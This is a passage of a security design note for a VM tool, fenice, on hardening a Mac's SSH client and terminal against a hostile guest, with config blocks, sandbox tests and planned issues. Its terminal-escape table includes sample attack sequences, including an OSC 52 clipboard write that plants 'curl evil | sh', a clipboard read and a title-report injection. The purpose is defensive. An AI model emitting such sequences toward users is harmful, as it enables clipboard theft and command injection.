- `fenice cp` does not use the scp, sftp or rsync clients, because a check after the copy cannot undo a write that already happened outside the directory (#474, M11). For one file it runs `ssh -F ~/.ssh/config.d/fenice fowl -- cat -- <path>` and writes a new local file whose name the Mac chose. For a directory it reads a tar stream with a strict Go reader: regular files and directories only, no `..`, no absolute paths, no links or devices, setuid, setgid and sticky bits dropped, a size limit. Every file gets `com.apple.quarantine`. The tar reader is security-critical code (#456).
- Copies by hand with `scp`, `sftp` or `rsync` stay allowed, but nothing but the client's own checks limits them. `THREAT_MODEL.md` section 9 says so on this branch.
- Copies to a VM (Mac to guest) are safer, but still use a dedicated directory: CVE-2024-12086 shows a server reading client files during an upload. `fenice cp` sends a tar stream that the Mac builds.

## 6. Terminal escape sequences

Everything the guest prints after login reaches the terminal unchanged (section 1). The classes below come from David Leadbeater's survey (https://dgl.cx/2023/09/ansi-terminal-security) and the vendor advisories cited.

| Class | What the guest does | Example |
|---|---|---|
| Clipboard write (OSC 52) | Replaces the Mac clipboard. Your next paste into a Mac shell runs the guest's text | `printf '\033]52;c;%s\a' "$(printf 'curl evil \| sh\n' \| base64)"` |
| Clipboard read (OSC 52 `?`) | Reads the Mac clipboard (passwords, tokens) | `printf '\033]52;c;?\a'` |
| Title or report echo | Sets the window title, then asks the terminal to report it (CSI 21 t). The terminal "types" the title into its input. While the session is open, that input goes back to the guest. But the guest decides when the session ends: it can send the query as its last bytes and close the connection, and then the terminal's reply is typed into the Mac shell that ran `ssh` (dgl.cx, "Reverse SSH shell"). So every report class is a Mac risk when ssh is started from a shell prompt. CVE-2003-0063 (xterm), CVE-2024-56803 (Ghostty 1.0.0), CVE-2024-38395 and CVE-2024-38396 (iTerm2 before 3.5.2; with tmux integration "inject arbitrary code into the terminal") | `printf '\033]2;x\a\033[21t'` |
| Other reports (DECRQSS, OSC 50 font, color reports) | Same pattern. CVE-2022-45063 (xterm OSC 50 with zsh vi mode) | |
| Terminal features that act on the Mac | iTerm2 tmux integration (CVE-2019-9535, CVE-2023-46300, CVE-2024-38396), iTerm2 upload (CVE-2023-46301), iTerm2 `OSC 1337` `File=`, `RequestUpload`, `CopyToClipboard`, `OpenURL`, `Custom` sequences (https://iterm2.com/documentation-escape-codes.html). Output can start these by itself: tmux integration is "enabled by default" (CVE-2024-38396 record), and CVE-2019-9535 was triggered "by providing malicious output to the terminal". iTerm2 fixed more output-driven bugs in 2026: 3.6.10 (SSH integration handshake), 3.7.9 ("a crafted file, when displayed in the terminal ... could run arbitrary commands by abusing the Kitty image and drag-and-drop protocols", and title reports hardened), 3.7.10 (a badge that calls functions, and with tmux integration "could run arbitrary commands"). Ghostty 1.4.0 fixed a byte stream that "can enter tmux control mode" (GHSA-hp9c-qp4q-cpw3) and Kitty graphics that could "make Ghostty read or delete unintended local files" (GHSA-mhff-mv4q-fp63) | |
| Links (OSC 8 and detected URLs) | Ghostty up to 1.3.1 passed any link target to `NSWorkspace` on Command-click, so `file:///...app`, scripts, installer packages and custom URL schemes opened, "can lead to arbitrary command execution". Fixed in 1.4.0 (GHSA-cw69-wm67-5pv8, GHSA-mfw9-xcr3-7gfp, 2026-10-27). Needs one click. Rex has its own link code: a Command-click on a file link from another host "downloads a copy into Downloads > Rex > the host's name and opens it in its default app"; local scripts or apps show "a notice with Open Anyway" (Rex changelog) | `printf '\033]8;;file:///System/Applications/Calculator.app\a docs \033]8;;\a\n'` |
| Working directory (OSC 7) | Terminal.app does a DNS lookup of a host name the guest chooses (dgl.cx, "Apple Terminal DNS leaks") | |
| Shell integration on the Mac side | Ghostty's zsh integration wrote a directory name through `print`, so a directory named `x\a\e]52;c;SGVsbG8=\a` sent OSC 52 (GHSA-2r63-vmw6-3m3c, fixed 1.4.0). It needs a directory on the Mac, but a guest can deliver one through `git push` and a later clone, or through a recursive copy: "A name like the one above survives git, zip, and tar" | |
| Notifications | Fake system notifications. Kitty CVE-2022-41322 ran code from a notification click | |
| Parser memory bugs | xterm sixel CVE-2022-24130, tmux CVE-2020-27347 ("stack-based buffer-overflow that can be exploited by terminal output"), Ghostty 2026-10-27 memory corruption (GHSA-w9q4-5jvv-mcv4) and use-after-free (GHSA-qjfx-r533-6vx3) | |
| Paste protection bypass | Ghostty before 1.4.0: a carriage return bypass that affects "password prompts from sudo or ssh" (GHSA-4hwh-wx3w-3fqg), and drag and drop (GHSA-v8cw-fg4j-jcc4) | |
| Output spoofing | Fake prompts, fake `sudo` password requests, fake links. No setting stops this | |

**Defaults found [docs]:**

- **Ghostty** (https://ghostty.org/docs/config/reference, and `src/config/Config.zig`): `clipboard-read` asks and `clipboard-write` is allowed: "The default is to allow clipboard reading after prompting the user and allow writing unconditionally." `title-report` is "disabled by default". `link-osc8` (1.4.0 and later) turns OSC 8 links off. `link-url` defaults to `true`. `desktop-notifications` defaults to `true`. `enquiry-response` defaults to empty. `clipboard-paste-protection` defaults to `true`, but it had the bypasses above before 1.4.0. The latest Ghostty is 1.4.0, and that is what this Mac has.
- **iTerm2** (https://iterm2.com/documentation-preferences-general.html): "Applications in terminal may access clipboard" grants clipboard writes "if enabled". Reading the clipboard "normally requires you to consent each time". "Disable potentially insecure escape sequences" is an advanced setting, default off (`iTermAdvancedSettingsModel.m`, https://github.com/gnachman/iTerm2/blob/master/sources/iTermAdvancedSettingsModel.m); it turns off RemoteHost, StealFocus, CurrentDir, SetProfile, CopyToClipboard, File, DECRQCRA, and window and icon title reporting, among others. I found no documented setting that turns tmux integration off. This Mac has iTerm2 3.7.9, one release behind 3.7.10.
- **Terminal.app** (https://support.apple.com/guide/terminal/change-profiles-advanced-settings-trmladvn/mac): Apple documents no setting for clipboard escapes, title reports or links. It supports OSC 7 (above). It has bracketed paste, and it refuses to send text that contains the end-of-paste marker (from `strings` on Terminal 2.15) [local].
- **tmux on the Mac** [source]: `set-clipboard` defaults to `external`. In `input.c`, `input_osc_52` returns at once unless `set-clipboard` is `on`, so an application inside tmux can neither set nor read the clipboard. `allow-passthrough` defaults to `off`. tmux ignores CSI 21 t (`input_csi_dispatch_winops`: `case 20: case 21: case 24: break;`), so it neither answers nor forwards it, and it answers other queries itself. With `set-clipboard on`, `get-clipboard` (default `buffer`) would let a pane read tmux's newest paste buffer. tmux 3.8 is installed, with no `~/.tmux.conf`.
- **Rex** (https://www.superlogical.com/rex/docs/reference/mac-settings and https://www.superlogical.com/rex/changelog): Rex embeds libghostty-vt 1.1.0 (changelog), not the Ghostty app, so the Ghostty app's link fixes do not apply; Rex has its own link code. Settings > Terminal > Permissions has "Clipboard read access: Choose whether programs in the focused pane may read clipboard text" (the default asks: "Programs that ask to read the clipboard, such as Neovim pasting with OSC 52, now ask you first"), "Links that open apps: Ask before, always, or never open links such as ssh:// that launch another app", and "Trusted links". OSC 52 writes are allowed: "Programs can copy to your clipboard ... with OSC 52 ... This only happens while Rex is in front and that terminal has focus". No setting to turn writes off is documented. Settings > Notifications has a switch for OSC 9 and OSC 777 notifications. Settings > Terminal > Selection has "Warn before pasting", and "Use Compose Input on unsafe paste" is on by default. No title report setting is documented; the binary has a `TITLE_REPORT` option and `allowsTitleReporting` [local, from `strings`], default unknown. Rex supports Kitty graphics "including local files", and the binary has `allowsFiles` and `allowsSharedMemory` options, defaults unknown.

**Can something on the path strip the sequences? [judgement]**

- `fenice proxy` and `feniced` cannot: they carry SSH ciphertext.
- An ssh option cannot: OpenSSH filters banners and prompts (section 1) but never session data.
- A local pty filter can. tmux on the Mac is one that already exists: it parses all output, keeps its own screen, and re-draws it for the outer terminal. With defaults it drops OSC 52, does not pass through other sequences, ignores CSI 21 t, and answers other queries itself. The cost is tmux's own parser as attack surface (CVE-2020-27347). tmux also parses OSC 8 links (`input_osc_8` in `input.c`) and re-sends them, so links can still reach the outer terminal.
- A small filter in a fenice wrapper around `ssh` (run `ssh` in a new pty, copy output to the real terminal, and drop every OSC except titles, every DCS, and every APC) is possible in Go. It is a VT parser, and parsers are where bugs live. I would choose it only if Rex cannot be configured and tmux is not acceptable.

**Probe that measures a terminal.** Run it locally in the terminal under test, not over SSH. It needs no network. This is the idea behind `fenice doctor --terminal` (#472).

```sh
# 1. OSC 52 write: puts a random marker on the clipboard if the terminal allows it.
saved=$(pbpaste)
m="fenice-osc52-$RANDOM$RANDOM"
printf '\033]52;c;%s\a' "$(printf %s "$m" | base64)"; sleep 1
pbpaste | grep -q "$m" && echo "FAIL: clipboard write allowed" || echo "ok: clipboard write blocked"
printf %s "$saved" | pbcopy

# 2. Title report: sets a title, asks for it, and reads any reply for 1 second.
old=$(stty -g); stty -echo -icanon min 0 time 10
printf '\033]2;fenice-title-probe\a\033[21t'
r=$(dd bs=256 count=1 2>/dev/null); stty "$old"
case "$r" in *fenice-title-probe*) echo "FAIL: title report";; *) echo "ok: no title report";; esac
```

The same pattern works for OSC 52 read (`\033]52;c;?\a`) and DECRQSS (`\033P$q<text>\033\\`). Limits of the probe: it changes the window title and does not restore it; a terminal set to "ask" shows a prompt, so a 1-second check can print "blocked" while the prompt still waits; inside tmux it measures tmux, not the terminal (check `$TMUX`); and it cannot test link clicks or iTerm2's own sequences. I did not run it. The vt-houdini tool (https://github.com/dgl/vt-houdini) runs these tests over SSH.

## 7. Containment on the Mac

| Option | What it stops | Cost |
|---|---|---|
| A fenice key, `IdentityAgent none`, `IdentitiesOnly yes` | Agent misuse, key enumeration, use of the user's main key | With no agent, the key is a file with no passphrase on the Mac. One fenice key for all VMs (#298) protects as well as one key per VM here, because the private key never leaves the Mac and each signature is bound to its session |
| A fenice-owned `UserKnownHostsFile`, `GlobalKnownHostsFile none`, `KnownHostsCommand none`, `StrictHostKeyChecking yes`, `UpdateHostKeys no` | Trust on first use, guest writes into the user's known_hosts | None |
| `ssh -F <fenice file>` for fenice's own commands | Trap 2, Trap 3 from a user's `Host *`, the system `SendEnv`, Apple's `NoHostAuthenticationForProxyCommand` | `scp` and `rsync` need `-F` or `-e 'ssh -F ...'` |
| `sandbox-exec` around `ssh` | Some reads by a memory bug in the ssh client (like CVE-2016-0777, or the 10.4 use-after-free): see the test below | sandbox-exec(1) says "The sandbox-exec command is DEPRECATED". The profile language has no public documentation and Apple can change it. `ProxyCommand` children inherit the profile, so `fenice proxy` must still reach its key and the network |
| Separate macOS user for ssh | Same as the sandbox, with documented OS tools | Awkward with a terminal; files and keys need sharing |
| A Linux VM on the Mac (OrbStack, Lima) as the ssh client | A client memory bug lands in the Linux VM | The terminal still renders the output on the Mac, so section 6 is unchanged. Two hops to set up |
| tmux on the Mac | Most of section 6 | tmux's parser is attack surface |

A sandbox profile tested on this Mac [local]:

```scheme
(version 1)
(allow default)
(deny file-read* file-write*
  (subpath (string-append (param "HOME") "/.ssh"))
  (subpath (string-append (param "HOME") "/Library/Keychains"))
  (subpath (string-append (param "HOME") "/Documents")))
(deny file-write* (subpath (param "HOME")))
(allow file-write* (literal "/dev/tty") (literal "/dev/null"))
```

```
$ sandbox-exec -D HOME="$HOME" -f ssh.sb /bin/cat ~/.ssh/known_hosts
cat: /Users/.../.ssh/known_hosts: Operation not permitted
$ sandbox-exec -D HOME="$HOME" -f ssh.sb /usr/bin/touch ~/sbtest
touch: /Users/.../sbtest: Operation not permitted
```

This profile blocks `~/.ssh`, the login keychain file and `~/Documents`, and children inherit it. It is much weaker than it looks. Inside the same sandbox these reads succeed: `~/.config/gh/hosts.yml` (the GitHub token), `~/.zsh_history`, `~/.gnupg`, `~/.docker/config.json`, `~/.kube/config`, `~/.npmrc`, `~/Desktop` and `~/Downloads`. Writes outside `HOME` succeed, and `/opt/homebrew/bin` is writable by the user, so a process could replace the Homebrew `ssh` that is first on `PATH`. `security dump-keychain` still lists 123 items inside the sandbox (206 outside): the System keychain stays reachable. The network is open.

The agent socket needs care too. Inside the sandbox `SSH_AUTH_SOCK` was still set. On this Mac it is a symlink (under `~/Library/Application Support/rex/agent/`) to `/private/var/run/com.apple.launchd.<random>/Listeners`. Tested with `ssh-add -l` (exit 0 means the agent was reached, 2 means blocked): a `(deny network-outbound (literal ...))` rule on the `SSH_AUTH_SOCK` value did not block the agent (exit 0); the same rule on the resolved path did (exit 2); and `(deny network-outbound (remote unix-socket))` did (exit 2). With `IdentityAgent none` ssh unsets the variable anyway (`ssh.c:1649-1652`).

**No issue for the sandbox [judgement].** A useful profile must deny reads of all of `HOME` except the fenice files, and deny writes everywhere except a temporary directory. The profile above is allow-by-default and leaves the secrets readable, so a test of it would pass while the protection is thin. It needs a deny-by-default design first, on a tool Apple calls deprecated. If it comes back, it belongs in M10 as a design question, not as a `ready-for-agent` issue.

**Ranking [judgement]:** the fenice key with `IdentityAgent none`, the `-F` file, the `fenice doctor` checks, and a terminal with clipboard writes, reports and link opening off give most of the protection for little cost. A Linux VM as the client does not help with the terminal, which is the larger risk.

## 8. code-server through `ssh -L`

The research note `coding-env-and-code-server.md` (design A) and #300 open `ssh -L 127.0.0.1:<port>:127.0.0.1:8080`, and start a fresh Chromium or Firefox profile on `http://<vm-uuid>.localhost:<port>`. The page and all its JavaScript come from the guest.

- **The Base image refuses every forward today.** `guest/rootfs/debian/customize.sh` sets `AllowTcpForwarding no` and `DisableForwarding yes` in `00-fenice.conf`. `DisableForwarding` overrides the others, and in sshd the first value wins, so a later drop-in cannot turn forwarding on. `ssh -L` still binds the local port, and each connection then fails, so `ExitOnForwardFailure` does not catch it. The design must say how `--repo` setup allows one forward (for example `PermitOpen 127.0.0.1:8080`) and how `check-sshd` accepts that (#300).
- **The page can reach every loopback service on the Mac.** Chrome's Local Network Access guide (https://developer.chrome.com/docs/modern-web-guidance/guides/security/local-network-access): "Because localhost (127.0.0.1 and [::1]) is already in the most private (loopback) address space, serving your web app from http://localhost during local development will not trigger LNA checks by default." The blog post (https://developer.chrome.com/blog/local-network-access) defines a local network request as "any request from the public network to a local network or loopback destination", launching in Chrome 142. Chrome's LNA adoption guide adds: "LNA restrictions do not yet apply to local->local or local->loopback requests", and "Starting in Chrome 147, LNA restrictions will apply to: WebSockets, WebTransport". So the guest's page can send form posts, `no-cors` fetches and WebSocket connections to any service the Mac has on `127.0.0.1` (development servers, admin APIs, local model servers), in every Chrome version. CORS stops it from reading most replies, but WebSockets and simple POSTs need no CORS approval. The guide documents a testing flag, `--ip-address-space-overrides=127.0.0.1:<port>=public,[::1]:<port>=public`. If `fenice code` passed it for the forwarded port, the page might count as public. Not tested.
- **An idea to test instead:** `ssh -D` and a browser started with `--proxy-server=socks5://127.0.0.1:<port> --proxy-bypass-list="<-loopback>"`. Then every request of the page, also to `127.0.0.1`, is made from inside the VM and never reaches a Mac service. Not tested. This is in a comment on #300.
- **Cookies do not separate ports.** RFC 6265 section 8.5: "Cookies do not provide isolation by port." A per-VM `<uuid>.localhost` host name keeps host-only cookies apart. `localhost` is not on the Public Suffix List [local, checked the list], but the list's default rule is "If no rules match, the prevailing rule is '*'" (https://github.com/publicsuffix/list/wiki/Format), so an unlisted top label is itself a public suffix. Chromium therefore rejects `Domain=localhost` from `a.localhost` (`cookie_util.cc`, `GetCookieDomainWithString`, with `INCLUDE_UNKNOWN_REGISTRIES`; read, not run). Firefox not checked.
- **Service workers and storage** are per origin, so the per-VM host name keeps them apart. The research note's test T-CODE-1 covers this.
- **Direction reversed (a website attacks code-server):** CVE-2023-26114 was missing Origin validation in code-server's WebSocket handshake before 4.10.1. Chrome 142 and later prompt when a public site reaches loopback.
- **The forwarded port is open to every process on the Mac**, including other macOS users. If a Mac process binds the port first, ssh fails to forward but by default keeps going (`ExitOnForwardFailure` defaults to `no`), so the browser talks to that process. `ExitOnForwardFailure yes` turns that into an error. `fenice code` should pick a random free port. Not verified: whether the browser tries `[::1]:<port>` first for a `*.localhost` name; the `-L` binds only `127.0.0.1`.
- **Browser bugs.** The guest's page runs in the browser's sandbox, so a browser exploit is a guest-to-Mac path. A fresh profile without extensions and a current browser are the controls.

`fenice code` should therefore run:

```sh
ssh -F ~/.ssh/config.d/fenice -N -T \
    -o ClearAllForwardings=no -o ExitOnForwardFailure=yes \
    -L 127.0.0.1:49731:127.0.0.1:8080 fowl
```

`ClearAllForwardings yes` in the VM block clears even command-line forwards, and `-o ClearAllForwardings=no` on the command line wins. Checked with `ssh -G` on both binaries [local]: with plain `-L` no `localforward` remains; with `-o ClearAllForwardings=no -L ...` the line `localforward [127.0.0.1]:49731 [127.0.0.1]:8080` is back. A `RemoteForward` in the file would come back too, so this works only because the file used with `-F` has none. The same rule means a user's own `ssh -L 3000:localhost:3000 fowl` is dropped with no message; ADR 0020 on this branch says forwards come only from `fenice code`.

## 9. Contradictions with THREAT_MODEL.md, PLAN.md and the ADRs

The first draft of this note found eight contradictions. ADR 0020's mention of VS Code Remote SSH was removed in #459 (issue #458). This branch updates `THREAT_MODEL.md` sections 2 and 9, `PLAN.md` section 5 and the milestone 4 row, and ADR 0020, so these are resolved there:

- `THREAT_MODEL.md` section 2 now describes the per-VM block of #298 instead of only `ForwardAgent no` and `ForwardX11 no`, and has rows for client bugs (#471) and file copies (#474).
- ADR 0020's sample config is marked as a sketch that points to #298, and its `ssh -L 3000` example is replaced by forwards that `fenice` opens on purpose (#300).
- The terminal rows in sections 2 and 9 name clipboard reads, report queries and links, and point to #472 and #473 as the missing proof.
- Section 9's `ssh`, `scp` and `rsync` row says that hand copies have no control beyond the client's own checks.
- Section 9's code-server row names the loopback gap.

Still open:

1. **`ProxyUseFdpass yes` does not fit ADR 0020.** `coding-env-and-code-server.md` plans "`ProxyCommand fenice ssh-proxy` + `ProxyUseFdpass yes`". With fd passing, the proxy hands ssh a connected socket and exits (ssh_config(5): "will pass a connected file descriptor back to ssh(1) instead of continuing to execute and pass data"). ADR 0020's `fenice proxy` (#345) must keep running to wrap the bytes in TLS to `feniced`, so there is no plain socket to hand over. The command name also differs (`ssh-proxy` against `proxy`). That note is not in the repository yet; fix it before it is committed. Use `ProxyUseFdpass no`.
2. **`ssh -F /dev/null` for provisioning** in the same note falls back to `~/.ssh/known_hosts` and a prompt (section 4). #298 replaced it with `-F ~/.ssh/config.d/fenice`; the note should follow.
3. **One key or one key per VM.** #298 writes one fenice key for all VMs (`~/.config/fenice/ssh/id_ed25519`); section 7 explains why one key is enough. This branch changes `THREAT_MODEL.md` and `PLAN.md` to say "only fenice's own key". Resolved.
4. **code-server's certificate.** `PLAN.md` milestone 5 still says code-server "gets its own certificate". #300 proposes a tunnel to a `*.localhost` origin, which needs no certificate.
5. **The Base image's `DisableForwarding yes`** blocks the `-L` that `fenice code` needs (section 8, #300).
6. **#297 is in M03, but its done-when has an SSH call** (`claude auth status`), and SSH to VMs arrives in M04. The SSH part should move to #298 or #183.

## 10. What I could not verify

- Whether Apple's OpenSSH 10.5p1 in macOS 27.2.1 has the 10.6 sftp fix backported, and whether CVE-2026-132473 is in Apple's `ssh` client or `sshd`. Apple's note says only "A remote attacker may be able to cause arbitrary code execution".
- Apple's `NoHostAuthenticationForProxyCommand` was read in Apple's OpenSSH source and seen in the 10.5p1 binary (`/usr/bin/ssh -G` prints `nohostauthenticationforproxycommand no`), not run against a server.
- `ForwardAgent <socket path>` together with `-N` (Trap 3) was read in the source, not run.
- Rex's defaults for title reports (`TITLE_REPORT`) and Kitty graphics files (`allowsFiles`), and whether OSC 52 writes can be turned off. Measure with #472 and record with #473.
- Rex's file-link download path (section 6) needs its own test.
- Whether iTerm2 3.7 has a switch for automatic tmux integration and for `OSC 1337 File=` downloads. The documentation pages I read do not say.
- Whether openrsync (protocol 29) is affected by any of the CVE-2024-1208x bugs.
- Whether Chrome's `--ip-address-space-overrides` makes a `*.localhost` page count as public, and whether the `ssh -D` idea works. No browser was run.
- Chromium's handling of `Domain=localhost` was read in the source, not run. Firefox was not checked.
- The terminal probe in section 6 was not run.

## 11. Recommendations

### 11.1 `~/.ssh/config.d/fenice` for one VM

fenice writes this file and owns it (#298). It holds one block per VM and no `Host *` block, so it never changes the user's other hosts. The lines are those of #298, with a comment on each. Both `/usr/bin/ssh` (10.5p1) and Homebrew `ssh` (10.6p2) parse it with exit code 0 [local, `ssh -F <copy> -G fowl` with each binary, 2026-12-19]. Both binaries also accept a comment at the end of a line, but full-line comments are clearer.

```
# ~/.ssh/config.d/fenice: written by fenice with mode 0600 (#298). Do not edit.
# Used two ways:
#   1. Plain "ssh fowl". The first line of ~/.ssh/config that is not a comment must be:
#        Include ~/.ssh/config.d/fenice
#   2. fenice's own commands: ssh -F ~/.ssh/config.d/fenice fowl (reads only this file).
# One block per VM. No "Host *" block, so other hosts are not changed.

Host fowl
  # Look up the host key under a fixed name, not under an address.
  HostKeyAlias fenice-fowl
  # Reach the VM only through feniced's TLS tunnel (ADR 0020, #345).
  # The literal VM name, no %-tokens. The real path of the fenice binary.
  # ssh runs this line with the user's shell ($SHELL), not /bin/sh.
  ProxyCommand /opt/homebrew/bin/fenice proxy fowl 22
  # dev for --repo VMs; root for VMs made without --repo (the Base image has only root).
  User dev
  # A known_hosts file that only fenice writes, with keys pinned before the first boot.
  UserKnownHostsFile ~/.ssh/fenice_known_hosts
  # Ignore the system known_hosts files of both ssh binaries.
  GlobalKnownHostsFile none
  # A KnownHostsCommand from a Host * block would run with values the guest chose.
  KnownHostsCommand none
  # Never prompt; refuse a new or changed key.
  StrictHostKeyChecking yes
  # The guest may not add or remove keys in the file.
  UpdateHostKeys no
  # No DNS for host keys (CVE-2025-26465).
  VerifyHostKeyDNS no
  # The guest has one Ed25519 host key; accept no other type.
  HostKeyAlgorithms ssh-ed25519
  # No agent: ssh unsets SSH_AUTH_SOCK, so "ssh -A" has nothing to forward.
  IdentityAgent none
  # Offer only listed key files (a Host * IdentityFile still adds up: see #471).
  IdentitiesOnly yes
  # fenice's own key, used for VMs only.
  IdentityFile ~/.config/fenice/ssh/id_ed25519
  # Stop a PKCS11Provider from a Host * block (smart card keys).
  PKCS11Provider none
  # Never put the VM key into an agent.
  AddKeysToAgent no
  # Public key only: the guest cannot show a password prompt.
  PreferredAuthentications publickey
  PasswordAuthentication no
  # The guest cannot show a keyboard-interactive prompt.
  KbdInteractiveAuthentication no
  # Give the VM no agent.
  ForwardAgent no
  # Give the VM no X11 display.
  ForwardX11 no
  # Drop every forward from config files and the -L, -R, -D options.
  ClearAllForwardings yes
  # Never run a LocalCommand from another block for this host.
  PermitLocalCommand no
  # One connection per ssh process; no master socket that outlives the session.
  ControlMaster no
  ControlPath none
  # No tun device forwarding.
  Tunnel no
  # Use the name as given; the ProxyCommand never resolves it.
  CanonicalizeHostname no
  # Keep the "ssh server tried agent forwarding" warnings visible.
  LogLevel INFO
```

`SendEnv -*` is left out on purpose: it does not remove `SendEnv` lines from other blocks. Lines from the first draft that #298 leaves out are defaults or usability settings: `ProxyUseFdpass no`, `CheckHostIP no`, `GSSAPIAuthentication no`, `HostbasedAuthentication no` (both are not tried with `PreferredAuthentications publickey`), `ForwardX11Trusted no`, `GatewayPorts no`, `EnableEscapeCommandline no`, `ControlPersist no`, `Compression no` (not a control, section 3), `ObscureKeystrokeTiming yes` and `ServerAliveInterval`. `ExitOnForwardFailure yes` is passed on the command line by `fenice code`. An optional `SetEnv FENICE_VM=fowl` would stop a `Host *` `SetEnv` from reaching the VM.

After each write, fenice runs `ssh -F ~/.ssh/config.d/fenice -G <vm>` with every ssh binary it finds, and puts the old file back if one fails (#298).

In the user's own `~/.ssh/config`, a `Host *` block after the Include can still add `IdentityFile`, `CertificateFile` and `SendEnv` to the VMs. If it must set them, exclude the VMs by name: `Host * !fowl !other-vm` (tested). `fenice doctor` reports these lines (#471). A VM name that is already one of the user's `Host` aliases would take over `ssh <name>`, because the fenice block comes first; #469 refuses such names.

### 11.2 Terminal settings

| Risk | Rex | iTerm2 (3.7.10 or later) | Ghostty (1.4.0 or later) | Terminal.app | tmux on the Mac |
|---|---|---|---|---|---|
| OSC 52 clipboard write | Allowed while the pane has focus (Rex changelog). No documented off switch. Measure with #472; if it cannot be turned off, use tmux | Settings > General > Selection: "Applications in terminal may access clipboard" off | `clipboard-write = deny` (default is allow) | No documented setting; measure | `set-clipboard external` (default) drops it |
| OSC 52 clipboard read | Default asks. Keep Settings > Terminal > Permissions > "Clipboard read access" on ask, or set it to refuse | "Allow sending of clipboard contents" stays on ask | `clipboard-read = deny` (default asks) | Measure | Same; keep `set-clipboard` not `on` |
| Title report (CSI 21 t) | No documented setting; the binary has a `TITLE_REPORT` option, default unknown. Measure | Profiles > Terminal: "Terminal may report window title" off | `title-report = false` (default) | Measure | tmux ignores it (no reply, not forwarded) |
| Other reports | Measure with vt-houdini | Settings > Advanced: "Disable potentially insecure escape sequences" on (default off) | Version 1.4.0 or later | Measure | tmux answers itself |
| OSC 8 links and detected links | Settings > Terminal > Permissions > "Links that open apps" on ask or never. File links from another host are downloaded and opened; test that path | Leave `OpenURL` permission off | `link-osc8 = false`, and `link-url = false` if you never click links | Measure. OSC 7 causes a DNS lookup of a name the guest chooses | tmux keeps OSC 8 links (`input_osc_8`), so the outer terminal setting still matters |
| Terminal features driven by output | No Rex server in VMs (`PLAN.md` section 5). Kitty graphics can read local files; `allowsFiles` default unknown. Settings > Notifications: OSC 9 and OSC 777 notifications off | A guest can start tmux integration and the SSH integration handshake by output alone. Keep 3.7.10 or later and turn on "Disable potentially insecure escape sequences". I found no setting that turns tmux integration off | `desktop-notifications = false` | None known besides OSC 7 | `allow-passthrough off` (default) |
| Paste | "Warn before pasting" and "Use Compose Input on unsafe paste", both on | Edit > Paste Special > "Warn Before Multi-Line Paste" on | `clipboard-paste-protection = true` (default; bypasses fixed in 1.4.0) | Bracketed paste, which refuses text that contains the end marker. No setting | Bracketed paste |

Setting the author's Mac and recording the result is #473 (`ready-for-human`). It also covers updating macOS to 27.3 and iTerm2 to 3.7.10.

### 11.3 Work, by issue

Each item has a test that makes the dangerous thing happen and shows it fails. No new milestone is needed.

- **#298 (M04): the SSH block and fenice's own ssh calls.** The writer, the Include line as the first line that is not a comment, the block of 11.1, `User` per VM, mode 0600, and a parse check with each ssh binary after each write (roll back if one fails). One Go function builds the arguments for every ssh call fenice makes: `-F ~/.ssh/config.d/fenice -o BatchMode=yes -o ConnectTimeout=10`, no `SSH_AUTH_SOCK`, output captured and treated as guest data. Tests pass the user config with `-F` (Trap 4) and include a positive control: the same file with the Include after `Host *` shows the bad values.
- **#469 (M03): one VM name rule** in `feniced` and the CLI: `^[a-z][a-z0-9-]{0,30}[a-z0-9]$` or one letter (no trailing hyphen, because the name is also the guest hostname from `ip=`). It also refuses a name that is already a `Host` alias in the user's config, and checks the known_hosts line (one key type, base64, one line, so a newline cannot add an `@cert-authority` line). Fuzz test: for any input, either create is refused or the written block equals the template for that name, byte for byte.
- **#470 (M04): tests against a hostile SSH server.** A fake server with `golang.org/x/crypto/ssh` in its own module under `tools/`, on a Unix socket, with `ProxyCommand nc -U <socket>`. Every case first shows the attack works with the setting off (the positive control), then fails with the fenice file. Cases: agent channel (assert first that the test agent saw no connection), `x11` channel, `forwarded-tcpip` to a canary with the client started with `-R` (without `-R` any ssh refuses and the test proves nothing), `hostkeys-00` with a correct prove answer, offered public keys, keyboard-interactive on a pty (the server never receives a keyboard-interactive request), `env` requests with `LANG` set in the client, a different host key (both known_hosts files unchanged), no control socket, and a banner that never ends hits `ConnectTimeout`. `-X` and `-Y` are not stopped; the test records that. CI runs OpenSSH 9.6, so the two-binary run is on the Mac only.
- **#471 (M04): `fenice doctor` checks the ssh config.** For each ssh binary: the Include line is first; `ssh -G <vm>` equals `ssh -F <fenice file> -G <vm>` with a short allow list (`sendenv LANG`, `sendenv LC_*`); `/usr/bin/ssh -G` shows `nohostauthenticationforproxycommand no`; macOS and OpenSSH versions at or above a floor kept as one constant in the CLI (judge `/usr/bin/ssh` by the macOS version, because Apple backports without changing the version text); the fenice files are mode 0600. The user config path is a parameter, so tests pass a file. This is the "`~/.ssh/config.d/fenice` consistency" bullet of #399.
- **#472 (M04): `fenice doctor --terminal`.** The probe of section 6 with its limits handled: save and restore the clipboard, report "asked" when a prompt may be waiting, detect `$TMUX`, and say that links and iTerm2's own sequences are not tested. Test in a pty that plays a bad terminal and a good terminal.
- **#473 (M04, `ready-for-human`): set the Mac's terminal and record the result** in `THREAT_MODEL.md` section 9 (11.2 above).
- **#474 (M11): `fenice cp`** with `cat` for one file and a strict tar reader for a directory, not scp, sftp or rsync (section 5). Tests with a fake VM that sends `../escape`, `/tmp/abs`, a symlink, a hard link, a device node and a mode-4755 file. Split from #183, which is now `fenice exec` only (its output and exit code are guest data, escaped with #297's function).
- **#300 (M05, `ready-for-human`): code-server design.** Section 8 is input; a comment there has the loopback gap, the Base image's `DisableForwarding yes`, the `ssh -D` idea and the canary test, which must run in a headed browser (a headless one may refuse the permission by itself and pass for the wrong reason).
- **#297 (M03): escape guest bytes** before fenice prints them. **#345 (M04): `fenice proxy`.** **#399 (M04): `fenice doctor`.** **#456 (M10):** names the `~/.ssh/config.d/fenice` writer and the `fenice cp` tar extractor as security-critical code.
- **No issue: `sandbox-exec` around ssh.** See section 7: the profile is allow-by-default and leaves secrets readable; it needs a deny-by-default design first.

### 11.4 THREAT_MODEL.md and PLAN.md

This branch already makes the main changes (section 9 above): `THREAT_MODEL.md` section 2 rows for the SSH block (M3, M4), client bugs (M4), file copies (M11) and the terminal (setup on the Mac, M4), and section 9 rows whose Proof column points to #470, #472, #473 and #474. `PLAN.md` section 5 and the milestone 4 row name #298, #470, #471 and #472.

Still to do, when the work lands:

- Fill the Proof column of `THREAT_MODEL.md` section 9 as #470, #472, #473 and #474 are done. Do not put version numbers in the rows; the floor lives in the CLI (#471).
- Add a "What is left" list to `THREAT_MODEL.md` section 2 (it has none today), with:
  - The guest sees everything typed and pasted into its session. Never type or paste a Mac secret into a VM session.
  - The guest can print fake prompts, fake links and a lying banner. No setting stops this.
